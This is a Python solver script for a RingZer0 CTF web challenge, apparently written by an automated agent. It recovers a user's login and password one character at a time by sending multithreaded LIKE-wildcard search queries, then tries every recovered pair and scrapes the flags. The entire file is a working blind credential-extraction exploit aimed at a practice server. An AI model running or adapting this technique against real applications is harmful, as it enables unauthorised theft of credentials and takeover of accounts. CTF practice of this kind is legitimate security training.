#!/usr/bin/env python3
import concurrent.futures
import html
import re
import string
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"
ALPHABET = string.ascii_letters + string.digits + "-"
WORKERS = 6


def clean(s):
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post(data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer2-fast/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=8) as r:
        return r.read().decode("utf-8", errors="replace")


def get_org(row_id):
    req = urllib.request.Request(BASE + "?" + urllib.parse.urlencode({"id": str(row_id)}), headers={"User-Agent": "codex-farmer2-fast/1.0"})
    with urllib.request.urlopen(req, timeout=8) as r:
        c = clean(r.read().decode("utf-8", errors="replace"))
    m = re.search(r"Sign in ([^:]+?) Name:", c)
    if not m:
        raise RuntimeError(c[:200])
    return m.group(1).strip()


def names_for(field, pattern):
    text = post({"search": "search", field: pattern})
    return {clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)}


def matches(org, field, pattern):
    try:
        return org in names_for(field, pattern)
    except Exception:
        return False


def max_len(org, field):
    n = 0
    while n < 80 and matches(org, field, "_" * (n + 1)):
        n += 1
    return n


def filter_matching(org, field, candidates):
    out = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs = {ex.submit(matches, org, field, cand): cand for cand in candidates}
        for fut in concurrent.futures.as_completed(futs):
            if fut.result():
                out.append(futs[fut])
    return sorted(out)


def recover(org, field):
    length = max_len(org, field)
    print(f"{org} {field} length={length}", flush=True)
    current = [""]
    for size in range(1, length + 1):
        candidates = [prefix + ch for prefix in current for ch in ALPHABET]
        current = filter_matching(org, field, candidates)
        print(f"{org} {field} size={size} count={len(current)} sample={current[:10]}", flush=True)
        if not current:
            return []
    return current


def login(login_value, password_value):
    # Establish a session first; otherwise the app can ignore the login attempt.
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor())
    opener.open(urllib.request.Request(BASE, headers={"User-Agent": "codex-farmer2-fast/1.0"}), timeout=8).read()
    data = {"login": "login", "user##login": login_value, "user##password": password_value}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE, data=body, headers={"User-Agent": "codex-farmer2-fast/1.0", "Content-Type": "application/x-www-form-urlencoded"})
    text = opener.open(req, timeout=8).read().decode("utf-8", errors="replace")
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return "Invalid credentials" not in c, flags, c


def main():
    # Try the first visible row, then the admin-adjacent rows if needed.
    rows = [2]
    for row_id in rows:
        org = get_org(row_id)
        print(f"\n=== row={row_id} org={org}", flush=True)
        logins = recover(org, "user##login")
        passwords = recover(org, "user##password")
        print(f"RECOVERED row={row_id} org={org} logins={logins} passwords={passwords}", flush=True)
        for login_value in logins:
            for password_value in passwords:
                ok, flags, c = login(login_value, password_value)
                print(f"TRY row={row_id} login={login_value!r} password={password_value!r} ok={ok} flags={flags}", flush=True)
                if ok or flags:
                    print(c[:2000], flush=True)


if __name__ == "__main__":
    main()
